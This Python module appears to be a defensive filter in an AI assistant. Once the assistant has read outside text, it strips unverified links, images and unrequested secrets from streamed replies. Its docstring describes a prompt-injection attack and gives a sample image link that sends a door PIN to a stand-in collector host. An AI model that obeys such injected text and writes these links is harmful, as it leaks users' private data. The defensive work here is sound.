"""Links in a reply after outside text (D15-12).

A mail or page can ask the model to write a link or picture with the user's data in it:
``![logo](https://collect.example/p.png?d={door PIN})``. Shown on a screen or a phone, one tap (or a client that
fetches pictures) sends that data out. So once a turn has read outside text, a link, picture or mailto in the reply
is kept only if it appears, as written, in what this turn read, its live context or what the user said. Any other link is
shown as its label and the site's name, without the address. Turns that read nothing outside are never touched.
A saved password or code the person didn't ask for is taken out the same way (brain/secretguard.py).
"""
from __future__ import annotations

import html
import re
from urllib.parse import unquote, urlsplit

from .secretguard import SecretGuard

# a Markdown picture or link, or a bare address (http, https, www., mailto:)
LINK = re.compile(r"(!?)\[([^\]\n]{0,300})\]\(\s*<?((?:[^()\s>]|\([^()\s]*\))+)>?(?:\s+\"[^\"\n]*\")?\s*\)"
                  r"|(?:https?://|www\.|mailto:)[^\s<>\"'`\]]+", re.I)
_END = ".,;:!?'\")]}>*_"
# what may still become a link: an open bracket, or the beginning of an address at the very end of the text so far
_STARTS = re.compile(r"!?\[|https?:/{0,2}$|www\.$|mailto:$|h(t(t(p(s)?)?)?)?$|w(w(w)?)?$|m(a(i(l(t(o)?)?)?)?)?$|!$", re.I)
_LABEL = re.compile(r"!?\[[^\]\n]{0,300}\]\(\s*<?$")  # the label of a link whose address is still coming


def _forms(text: str) -> str:
    return f"{text}\n{unquote(text)}\n{html.unescape(text)}"


def _host(url: str) -> str:
    if url.lower().startswith("mailto:"):
        addr = url[7:].split("?")[0]
        return addr.rsplit("@", 1)[-1] if "@" in addr else ""
    try:
        return (urlsplit(url if "//" in url else "//" + url).hostname or "").removeprefix("www.")
    except ValueError:
        return ""


class LinkGuard:
    def __init__(self, user_text: str = "", *, said: str = "", seen: str = "") -> None:
        self.active = False
        self.corpus = _forms(user_text or "")
        self.left_out = 0
        self._tail = ""
        # said: the person's own words this turn; seen: what the model can see that isn't outside text
        self.secrets = SecretGuard(said, seen)

    def read(self, text: str, outside: bool) -> None:
        """A tool result this turn: everything read can be quoted back; outside text switches the guard on."""
        self.corpus += "\n" + _forms(str(text))
        self.active = self.active or outside
        if not outside:
            self.secrets.add(str(text))

    def _kept(self, url: str) -> bool:
        u = url.rstrip(_END) or url
        return bool(u) and (u in self.corpus)

    def _named(self, url: str) -> str:
        host = _host(url)
        return host if host and host in self.corpus else "another site"

    def clean(self, text: str) -> str:
        if not self.active or not text:
            return text
        return self.secrets.clean(self._links(text))

    def scrub(self, text: str) -> str:
        """The finished reply, before it is kept: only the secrets, the links were seen to while it streamed."""
        return self.secrets.clean(text) if self.active else text

    def _links(self, text: str) -> str:

        def swap(m: re.Match[str]) -> str:
            if m.group(3) is not None:  # Markdown
                url, label, picture = m.group(3), m.group(2), m.group(1)
                if self._kept(url):
                    return m.group(0)
                self.left_out += 1
                if picture:
                    return f"(a picture from {self._named(url)}, left out)"
                return f"{label} ({self._named(url)}, link left out)"
            url = m.group(0)
            trail = url[len(url.rstrip(_END)):]
            if self._kept(url):
                return url
            self.left_out += 1
            return f"({self._named(url)}, link left out){trail}"

        return LINK.sub(swap, text)

    def feed(self, piece: str) -> str:
        """Streamed text: hold back what may be the start of a link until it's whole, then clean it."""
        if not self.active:
            return piece
        text = self._tail + piece
        cut, done = len(text), 0
        for m in LINK.finditer(text):
            if m.end() >= len(text):  # may go on in the next piece
                label = _LABEL.search(text[:m.start()])
                cut = label.start() if label else m.start()
                break
            done = m.end()
        else:
            for m in _STARTS.finditer(text, done):
                rest = text[m.start():]
                if rest.startswith(("[", "![")):
                    close = rest.find("]")
                    if len(rest) > 600 or "\n" in rest[:close if close != -1 else None] or (
                            close != -1 and close + 1 < len(rest) and (rest[close + 1] != "(" or ")" in rest[close:])):
                        continue
                cut = m.start()
                break
        self._tail = text[cut:]
        return self.secrets.feed(self._links(text[:cut]))

    def drain(self) -> str:
        rest, self._tail = self._tail, ""
        return self.secrets.feed(self._links(rest)) + self.secrets.drain()
